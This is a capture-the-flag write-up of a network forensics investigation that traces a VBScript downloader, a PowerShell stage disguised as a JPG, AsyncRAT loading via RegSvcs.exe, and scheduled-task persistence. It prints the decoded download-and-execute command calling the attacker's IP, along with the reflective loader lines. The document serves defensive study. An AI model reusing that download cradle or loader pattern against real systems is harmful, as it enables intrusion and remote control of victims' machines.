# XLMRat: VBScript Downloader to AsyncRAT via a Fake JPG, PCAP Investigation

*Source: [XLMRat](https://cyberdefenders.org/blueteam-ctf-challenges/xlmrat/), CyberDefenders (Network Forensics, Easy)*

| | |
|---|---|
| **Category** | Network forensics / malware traffic |
| **Evidence** | `236-XLMRat.pcap` (1,550 packets, 611 kB, about 13 minutes) |
| **Tools** | tshark, capinfos, 7-Zip, file, sha256sum, Python 3, whois, VirusTotal |
| **Environment** | Google Colab (disposable cloud Linux runtime) |
| **MITRE ATT&CK** | [T1059.005](https://attack.mitre.org/techniques/T1059/005/) Visual Basic · [T1059.001](https://attack.mitre.org/techniques/T1059/001/) PowerShell · [T1036.008](https://attack.mitre.org/techniques/T1036/008/) Masquerade File Type · [T1620](https://attack.mitre.org/techniques/T1620/) Reflective Code Loading · [T1053.005](https://attack.mitre.org/techniques/T1053/005/) Scheduled Task · [T1218.009](https://attack.mitre.org/techniques/T1218/009/) Regsvcs/Regasm · [T1571](https://attack.mitre.org/techniques/T1571/) Non-Standard Port |
| **Date** | December 2026 |

## Summary

A machine was flagged for suspicious network traffic. The packet capture covers almost 13 minutes of traffic from one internal Windows host, **10.1.9.101**, on 9 January 2024. Apart from one DNS lookup, all of its traffic is with a single external address, **45.126.209.4**, hosted by ReliableSite.Net.

The victim first downloaded **xlm.txt**, a small VBScript that hides a PowerShell command by cutting it into 88 pieces. That command downloads `http://45.126.209.4:222/mdm.jpg` and runs it in memory. Despite its name, **mdm.jpg** is not an image: it is a PowerShell script carrying two Windows programs written out as hexadecimal text, a loader (a .NET DLL) and the malware itself (a .NET EXE), which VirusTotal identifies as **AsyncRAT**, a remote access trojan.

The script writes three files to `C:\Users\Public` (**Conted.ps1, Conted.bat, Conted.vbs**) and creates a scheduled task named **"Update Edge"** that runs them every 2 minutes. When they run, the loader is started in memory and is handed the malware together with the path of a legitimate Microsoft program, **RegSvcs.exe**, so that the malware can hide behind a trusted name.

At 141.7 seconds the victim looked up **madmrx.duckdns.org** and opened a connection to the same server on port **8808**, which stayed active until the end of the capture (more than 10 minutes) and sent more data out than it received. This is assessed as the command-and-control (C2) channel. That role is inferred from behaviour, because the TLS content is encrypted.

Weaknesses that made the attack possible: workstations can reach any internet IP on unusual ports, scripts and hidden PowerShell can run without restriction, downloads are trusted by their file extension, and any user can write scripts to `C:\Users\Public` and schedule them.

## Scenario and objectives

A compromised machine was flagged because of suspicious network traffic, and a packet capture was provided. The goals:

- Determine the attack method and identify the malicious payloads
- Find out which tools and techniques were used and how the malware operated after the compromise
- Reconstruct the timeline of events

## Environment and setup

The lab archive was not opened on the local machine. It was uploaded unopened to a Google Colab notebook, a disposable cloud Linux runtime, and all analysis was done there. Lines starting with `!` in a Colab cell run as shell commands. The malicious scripts and programs were only read and hashed, never executed.

```bash
!apt-get -qq update && apt-get -qq install -y tshark p7zip-full > /dev/null
!tshark -v | head -1
!7z x XLMRat.zip -p'<lab password>' -olab -y
!ls -laR lab
```

TShark 4.2.2 installed correctly (the "W: Skipping acquire" line is a harmless warning about an extra package source that Colab sets up for R). The archive extracted cleanly to `lab/236-XLMRat.pcap`, 611,383 bytes. The path was stored in a Python variable `P`, which Colab substitutes into every later command as `{P}`.

![Tool installation (TShark 4.2.2) and the start of the password-protected extraction](images/01-tool-install-extraction.png)

![Extraction complete and the extracted file 236-XLMRat.pcap](images/02-extraction-listing.png)

## Investigation

### 1. Capture triage: what is in the PCAP?

First, the big picture: capture metadata, which protocols are present, and which hosts talk to each other.

```python
P = "lab/236-XLMRat.pcap"
```
```bash
!capinfos {P}
!tshark -r {P} -qz io,phs
!tshark -r {P} -qz conv,ip
```

**Findings.** The capture holds 1,550 packets recorded on 9 January 2024 from 17:27:27 to 17:40:13, 766 seconds. (The SHA-256 shown is the fingerprint of the capture file itself, not of any malware.)

![capinfos metadata for 236-XLMRat.pcap](images/03-capinfos.png)

Only 4 frames are plain HTTP, which is readable, so that is where to look first: one reply contains text and one is of type "media". TLS (649 frames) is encrypted. There are exactly 2 DNS frames, one question and one answer.

| Conversation | Frames | Bytes | Start (s) | Duration (s) |
|---|---|---|---|---|
| 10.1.9.101 ↔ 45.126.209.4 | 1,548 | 586 kB (510 kB to the victim) | 0.00 | 766.37 |
| 10.1.9.101 ↔ 10.1.9.1 | 2 | 478 bytes | 141.35 | 0.33 |

Comparing the two tables assigns the roles. The 2 frames and 478 bytes with 10.1.9.1 are exactly the DNS traffic, so it is the local DNS server. The 1,548 frames with 45.126.209.4 are exactly the TCP total, so all HTTP and TLS traffic is with this one address, the only external one. 10.1.9.101 is a private address that receives most of the data, which fits the compromised machine. One detail stands out: the victim contacts 45.126.209.4 at 0 s, but the only DNS lookup comes at 141 s, so the first contact was apparently made directly by IP address. Normal browsing usually starts with a name.

![Protocol hierarchy (HTTP 4 frames, TLS 649, DNS 2) and the IPv4 conversation table](images/04-protocol-hierarchy-conversations.png)

### 2. What was downloaded, and the connections behind it

The next step listed every HTTP request and reply, the DNS exchange, and each TCP connection separately.

```bash
!tshark -r {P} -Y http -T fields -E header=y -e frame.number -e frame.time_relative -e ip.src -e ip.dst -e tcp.dstport -e http.request.method -e http.request.full_uri -e http.user_agent -e http.response.code -e http.content_type -e http.content_length
!tshark -r {P} -Y dns -T fields -E header=y -e frame.number -e frame.time_relative -e dns.qry.name -e dns.a
!tshark -r {P} -qz conv,tcp
```

**Findings.** The victim downloaded two files from the external server, over HTTP on port **222** instead of the usual 80:

| Frames | Time | Request | Reply |
|---|---|---|---|
| 4 / 7 | 0.30 s | `GET http://45.126.209.4:222/xlm.txt` | 200, text/plain, 1,974 bytes |
| 12 / 344 | 1.59 s | `GET http://45.126.209.4:222/mdm.jpg` | 200, image/jpeg, 431,208 bytes |

The second request follows the first reply by about one second, and it carries no user agent, while the first one identifies itself as an old Internet Explorer. This suggests that two different programs made them, and that xlm.txt may be a script that fetches mdm.jpg. The size of mdm.jpg is normal for a picture and is not suspicious in itself. "image/jpeg" is only what the server claims, so the content had to be checked.

The DNS lookup at 141.35 s is for **madmrx.duckdns.org**. DuckDNS is a free dynamic-DNS service, which lets an attacker move to a new IP address without changing the malware. The answer contains ten addresses, including 45.126.209.4, the only one the victim contacts.

| Start | Connection | Duration | Data | Role |
|---|---|---|---|---|
| 0.00 s | 49708 → 222 | 5.67 s | 3,198 bytes | Download of xlm.txt |
| 1.32 s | 49709 → 222 | 4.33 s | 449 kB, almost all to the victim | Download of mdm.jpg |
| 141.69 s | 49723 → 8808 | 624.68 s | 133 kB: 59 kB in, 73 kB out | Probable C2 (inferred) |

The third connection opens about 8 milliseconds after the DNS answer, on another unusual port. Start plus duration (141.69 + 624.68 = 766.37 s) equals the length of the capture, so it was active until the last packet. The victim also sends more than it receives, the opposite of a download.

![The two HTTP downloads on port 222, the DNS lookup of madmrx.duckdns.org and the TCP conversations (222 and 8808)](images/05-http-dns-tcp-conversations.png)

![Full user agent of the first request, content lengths and the rest of the DNS answer](images/06-user-agent-dns-answer.png)

### 3. xlm.txt: a hidden download command

Both files were rebuilt from the traffic and identified by content rather than by name. xlm.txt was printed in full, and the beginning of mdm.jpg was shown both as raw bytes and as text.

```bash
!tshark -r {P} -q --export-objects http,out
!ls -la out
!file out/*
!sha256sum out/*
!fold -w 150 out/xlm.txt
!head -c 64 out/mdm.jpg | od -A d -t x1z
!head -c 600 out/mdm.jpg
```

**Findings.** The exported sizes (1,974 and 431,208 bytes) match what the server announced, so both files are complete. `file` reports mdm.jpg as "Unicode text, UTF-8 (with BOM) text, with very long lines", so it is not an image.

![Exported files, sizes, types and SHA-256 hashes: mdm.jpg is text, not an image](images/07-exported-files-hashes.png)

xlm.txt is VBScript. It stores a command as 88 fragments of a few characters each, so a text search for "DownloadString" or the full URL finds nothing. The URL is visible only when the pieces are read in order.

![Pieces 32 to 55 of xlm.txt: the URL is split across pieces 42 to 56](images/08-xlm-txt-fragments.png)

The end of the script joins pieces 0 to 87 and launches the result through `WScript.Shell` with Cmd.exe and PowerShell. The options hide the window (`-WIND HIDDeN`), ignore the execution policy (`-eXeC BYPASS`), skip the user profile (`-NOP`) and never prompt (`-NONI`). The mixed capital letters are meant to evade simple text matching.

Below it, the first bytes of mdm.jpg are `ef bb bf` (the marker of a UTF-8 text file) instead of `ff d8 ff` (JPEG). Its content is a PowerShell script beginning with a variable, `$hexString_bbb`, that holds `4D_5A_90...`: `4D 5A` is "MZ", the first two bytes of a Windows program.

![End of xlm.txt (join loop and hidden PowerShell launch), then the first bytes and characters of mdm.jpg](images/09-xlm-txt-launch-mdm-bytes.png)

### 4. mdm.jpg: two hidden programs and a LOLBin

A short Python snippet joined the 88 pieces without executing them, and the first 200 characters of every line of mdm.jpg were printed (some lines are over 65,000 characters long).

```python
import re
t = open("out/xlm.txt").read()
print("".join(re.findall(r'LZeWX\(\d+\) = "(.*)"', t)))
```
```bash
!wc -l out/mdm.jpg
!cut -c1-200 out/mdm.jpg
```

**Findings.** The joined command contains one more trick: `'VAN'` is replaced by `'ADSTRING'`, so `DOWNLO` + `ADSTRING` becomes `DownloadString`. Cleaned up, it reads:

```powershell
IEX(New-Object Net.WebClient).DownloadString('http://45.126.209.4:222/mdm.jpg')
```

`DownloadString` fetches the file as text and `IEX` (Invoke-Expression) runs that text as code, so the `.jpg` extension has no effect other than disguise. `Net.WebClient` sends no user agent by default, which explains the empty one in section 2. The first malware stage was therefore downloaded from **`http://45.126.209.4:222/mdm.jpg`**. xlm.txt is malicious too, but it is the file that contains the command, not the one the command downloads.

mdm.jpg holds two programs, `$hexString_bbb` and `$hexString_pe`, both starting with `4D_5A`. Several names in the script are padded with `#` characters that are removed at run time. After removing them, the script shows the role of each program:

| Script line (cleaned) | Meaning |
|---|---|
| `$Fu = [Reflection.Assembly]::Load($pe)` | Load "pe" directly into memory, without saving it as a program file |
| `$Fu.GetType('NewPE2.PE') ... GetMethod('Execute')` | Find the function Execute inside "pe" |
| `$AC = C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe` | Path of a legitimate Microsoft .NET tool |
| `$VA = @($AC, $NKbb)` | Prepare two inputs: that path and the bytes of "bbb" |
| `$MZ.Invoke($null, $VA)` | Run Execute with those inputs |

So **pe is the loader** and **bbb is the malware** that it is told to run. The trusted Windows program abused for stealth, known as a LOLBin (living-off-the-land binary), is **`C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe`**. The script shows that the loader receives this path together with the malware. That the malware is injected into RegSvcs.exe is the most likely purpose, but it is inferred, because the code of the loader was not analysed.

![Decoded download command, the two hex-encoded programs and the code that loads "pe" and passes it RegSvcs.exe and "bbb"](images/10-decoded-command-loader.png)

### 5. Dropped files and persistence

The rest of the same output shows what the script leaves on the machine. Each `[IO.File]::WriteAllText` line creates one file in `C:\Users\Public`, a folder that normal users can write to:

| File | Content |
|---|---|
| `Conted.ps1` | The PowerShell code from section 4: both programs and the loading steps |
| `Conted.bat` | Starts PowerShell hidden, with the execution policy bypassed, to run Conted.ps1 |
| `Conted.vbs` | Starts Conted.bat with visibility 0, so no window appears |

The script then uses the `Schedule.Service` object to register a scheduled task named **"Update Edge"**, which looks like a browser update. Its action is `C:\Users\Public\Conted.vbs` and its repetition interval is `PT2M`, every 2 minutes. This is the persistence mechanism: the malware can be started again after it is closed. The full chain is:

```
Update Edge (task) > Conted.vbs > Conted.bat > Conted.ps1 > loader in memory > malware via RegSvcs.exe
```

This also gives a likely explanation for the quiet period before the C2 connection. mdm.jpg had arrived by 3.4 s; adding the pauses in the scripts (2 + 5 + 5 s) and one 2-minute interval gives about 135 s, close to the 141.7 s observed, with the remainder probably spent converting the programs (inferred).

![Conted.ps1 and Conted.bat are written to C:\Users\Public; start of the VBScript content](images/11-dropped-ps1-bat.png)

![Conted.vbs is written, and the scheduled task is defined ("Runs a script every 2 minutes")](images/12-dropped-vbs-task.png)

![Task trigger PT2M, action Conted.vbs, registered under the name "Update Edge"](images/13-scheduled-task.png)

### 6. Rebuilding the malware: hash and compile time

The SHA-256 of mdm.jpg is only the fingerprint of the script around the malware. To fingerprint the malware itself, both hex blocks were converted back into files. The same code reads the compile time and the EXE/DLL flag from the program (PE) header. Nothing was executed.

```python
import re, hashlib, struct, datetime
s = open("out/mdm.jpg", encoding="utf-8-sig").read()
for name, h in re.findall(r'\$hexString_(\w+) = "([0-9A-Fa-f_]+)"', s):
    b = bytes.fromhex(h.replace("_", ""))
    open(f"out/{name}.bin", "wb").write(b)
    pe = struct.unpack_from("<I", b, 0x3C)[0]
    ts = struct.unpack_from("<I", b, pe + 8)[0]
    flags = struct.unpack_from("<H", b, pe + 22)[0]
    print(name, len(b), "bytes", b[:2], "DLL" if flags & 0x2000 else "EXE")
    print(" SHA256 :", hashlib.sha256(b).hexdigest())
    print(" Compiled:", datetime.datetime.fromtimestamp(ts, datetime.timezone.utc))
```
```bash
!file out/*.bin
```

**Findings.**

| | bbb | pe |
|---|---|---|
| **Role** | Malware | Loader |
| **Type** | PE32 EXE (GUI), .NET | PE32 DLL (console), .NET |
| **Size** | 66,560 bytes | 76,288 bytes |
| **SHA-256** | `1eb7b02e18f67420f42b1d94e74f3b6289d92672a0fb1786c30c03d68e81d798` | `2c6c4cd045537e2586eab73072d790af362e37e6d4112b1d01f15574491296b8` |
| **Compiled (UTC)** | 2023-10-30 15:08:44 | 2046-08-20 23:58:55 |

The file types support the roles found in the script: a DLL needs another program to call it, while an EXE is a complete program. The malware executable is **bbb**, compiled on **2023-10-30 15:08 UTC**, about ten weeks before the attack. The loader's date in 2046 is impossible: it was either forged or filled in by the build tool, a reminder that compile times are clues rather than proof.

![Both programs rebuilt from the hex text, with SHA-256, compile time and file type](images/14-rebuilt-pe-hashes.png)

### 7. Identifying the malware family

The SHA-256 of bbb was searched on VirusTotal. Only the hash was looked up; the file was not uploaded.

**Findings.** The popular threat label is `trojan.asyncrat/msil` and the family labels are asyncrat, msil and crysan. AliCloud, the Alibaba engine visible in the results, names it `Rat:Win/AsyncRAT.Stub`, and 12 of the 24 engines visible in the screenshot name AsyncRAT, including BitDefender, ESET-NOD32, Fortinet and Elastic. The family is **AsyncRAT**, an open-source .NET remote access tool that is widely abused to control infected machines. This independently confirms that bbb is the malware and not the loader.

![VirusTotal results for the SHA-256 of bbb: threat label trojan.asyncrat/msil; AliCloud detects Rat:Win/AsyncRAT.Stub](images/15-virustotal-asyncrat.png)

### 8. Who hosts the attacker's server

The owner of 45.126.209.4 was looked up with whois, which queries the public registry of IP address ranges.

```bash
!apt-get -qq install -y whois > /dev/null
!whois 45.126.209.4
```

**Findings.** The range 45.126.208.0 to 45.126.211.255 has the netname RELIABLESITE-AP and the description **ReliableSite.Net LLC**, a company that rents out servers. The record was last modified on 15 August 2023, before the attack, so the owner was the same at that time. The route 45.126.209.0/24 is announced by AS23470.

![whois 45.126.209.4: the range belongs to ReliableSite.Net LLC](images/16-whois.png)

![Route 45.126.209.0/24, origin AS23470](images/17-whois-route.png)

VirusTotal can also be used to find the provider. Searching for the IP address and opening the Details tab shows the owner in the field Autonomous System Label: ReliableSite.Net LLC, AS 23470, network 45.126.208.0/22. This matches whois. The same page shows that 12 of 92 vendors flag the address as malicious, which is useful supporting evidence but reflects its current reputation, not its reputation at the time of the attack.

![VirusTotal Details tab for 45.126.209.4: Autonomous System Label ReliableSite.Net LLC (AS 23470)](images/18-virustotal-asn.png)

## Indicators of compromise

| Type | Value | Role |
|---|---|---|
| IP | `45.126.209.4` (ports 222, 8808) | Payload server and suspected C2 (ReliableSite.Net, AS23470) |
| Domain | `madmrx.duckdns.org` | C2 name (dynamic DNS) |
| URL | `http://45.126.209.4:222/xlm.txt` | VBScript downloader |
| URL | `http://45.126.209.4:222/mdm.jpg` | PowerShell stage disguised as an image |
| SHA-256 | `1eb7b02e18f67420f42b1d94e74f3b6289d92672a0fb1786c30c03d68e81d798` | AsyncRAT executable (bbb) |
| SHA-256 | `2c6c4cd045537e2586eab73072d790af362e37e6d4112b1d01f15574491296b8` | .NET loader DLL (pe) |
| Files | `C:\Users\Public\Conted.ps1`, `Conted.bat`, `Conted.vbs` | Dropped persistence scripts |
| Scheduled task | `Update Edge` (every 2 minutes) | Persistence |

## Attack timeline

Times are seconds from the start of the capture (9 Jan 2024, 17:27:27).

| Time | Stage | Event |
|---|---|---|
| 0.30 s (frame 4) | Execution | Victim requests xlm.txt from 45.126.209.4:222. What triggered this request is not visible in the capture |
| 0.56 to 1.59 s | Execution | xlm.txt runs and starts a hidden PowerShell (from the script; process activity is not visible in a PCAP) |
| 1.59 s (frame 12) | Execution | PowerShell requests mdm.jpg; the 431,208-byte reply is complete at 3.45 s (frame 344) |
| after 3.45 s | Persistence | Conted.ps1, .bat and .vbs written; task "Update Edge" created (from the script) |
| about 2 min later | Stealth | The task starts the chain; the loader runs AsyncRAT using RegSvcs.exe (timing and injection inferred) |
| 141.35 s (frame 350) | Command and control | DNS lookup of madmrx.duckdns.org, answered with 45.126.209.4 among others |
| 141.69 s | Command and control | Connection to 45.126.209.4:8808 (inferred C2), active until the capture ends at 766.37 s |

## Key commands and filters

`{P}` is the PCAP path variable.

| # | Command | Purpose |
|---|---|---|
| 1 | `tshark -r {P} -Y http -T fields -E header=y -e frame.number -e frame.time_relative -e ip.src -e ip.dst -e tcp.dstport -e http.request.method -e http.request.full_uri -e http.user_agent -e http.response.code -e http.content_type -e http.content_length` | Lists each web request and reply in order: revealed xlm.txt, then mdm.jpg, on port 222 |
| 2 | `tshark -r {P} -qz conv,tcp` | Separates each TCP connection: revealed the 10-minute session on port 8808 |
| 3 | `tshark -r {P} -q --export-objects http,out`<br>`file out/*` | Rebuilds the downloaded files and identifies them by content: mdm.jpg is text, not an image |
| 4 | `print("".join(re.findall(r'LZeWX\(\d+\) = "(.*)"', t)))`<br>`cut -c1-200 out/mdm.jpg` | Joins the hidden command without running it, then shows the script inside mdm.jpg |
| 5 | `whois 45.126.209.4` | Finds the owner of the attacker's IP address |

**Wireshark equivalents:**

| Filter / action | Shows |
|---|---|
| `http.request \|\| http.response` | The two downloads and their replies |
| File > Export Objects > HTTP | Saves xlm.txt and mdm.jpg |
| `dns.qry.name == "madmrx.duckdns.org"` | The lookup before the C2 connection |
| `tcp.port == 8808` (Statistics > Conversations > TCP) | The suspected C2 session and its duration |

## Lesson learned

**Judge a file or a variable by what it does, not by what it is called.** Almost every name in this attack was misleading. mdm.jpg was a script, "Update Edge" was malware persistence, and RegSvcs.exe is a genuine Microsoft program used as cover. The variable names caused a real mistake during the analysis: `$hexString_bbb` was first taken for the loader and `$hexString_pe` for the malware, which would have given the wrong hash and the wrong compile time for the malware. Following the code settled it: pe is loaded and its Execute function is called, while bbb is only handed over to be run. The file types (DLL and EXE) and the VirusTotal result then confirmed it.

A related lesson came from the dropped files: the first reading of the output found only two of them, because the third one, Conted.vbs, is written much further down. A long output has to be read to the end before drawing a conclusion.

## Weaknesses exploited and how to fix them

| Stage | Weakness | Defense |
|---|---|---|
| Download | Workstations can reach any internet IP on unusual ports (222) | Egress filtering through a proxy; allow only the ports and destinations that are needed |
| Disguise | A script is accepted as an image because of its name | Web proxy or IDS that inspects content type by content: an image/jpeg reply must start with `ff d8 ff` |
| Execution | VBScript and hidden PowerShell run without restriction | Disable Windows Script Host for standard users; PowerShell Constrained Language Mode, script block logging and AMSI |
| Persistence | Users can write scripts to `C:\Users\Public` and schedule them | AppLocker / WDAC rules for user-writable folders; alert on new scheduled tasks (Event ID 4698) |
| Stealth | RegSvcs.exe is trusted because Microsoft signs it | EDR rules for RegSvcs.exe started by PowerShell or making network connections |
| C2 | Dynamic-DNS names can be resolved | DNS policy that blocks or alerts on dynamic-DNS providers such as duckdns.org |

## Detection opportunities

- **Network:** HTTP to a bare IP on a non-standard port; a request with no user agent; an "image" whose content is text; a DuckDNS lookup followed by a long session on port 8808 that sends more than it receives.
- **Host:** a script host starting cmd.exe and PowerShell with hidden-window and execution-policy-bypass options; Conted.ps1, Conted.bat or Conted.vbs in `C:\Users\Public`; a task named "Update Edge" that repeats every 2 minutes.
- **Threat intelligence:** the SHA-256 hashes of the malware and the loader, 45.126.209.4 and madmrx.duckdns.org can be added to blocklists. The other addresses returned for that name should not be blocked without further checks, because the victim never contacted them.

## Limitations

- Initial access is unknown. The capture starts with the request for xlm.txt and does not show what caused it (for example a malicious document or a phishing link).
- The role of port 8808 as AsyncRAT C2 is inferred from timing and behaviour. The TLS content was not decrypted, so what was sent is unknown.
- Injection into RegSvcs.exe is inferred from the inputs given to the loader. The dropped files, the task and the processes come from reading the scripts, not from the infected machine; a sandbox run or host logs would confirm them.
- The Alibaba detection cited is the AliCloud row (Alibaba's cloud security engine) visible in the VirusTotal screenshot; no separate "Alibaba" row was seen in the part captured.
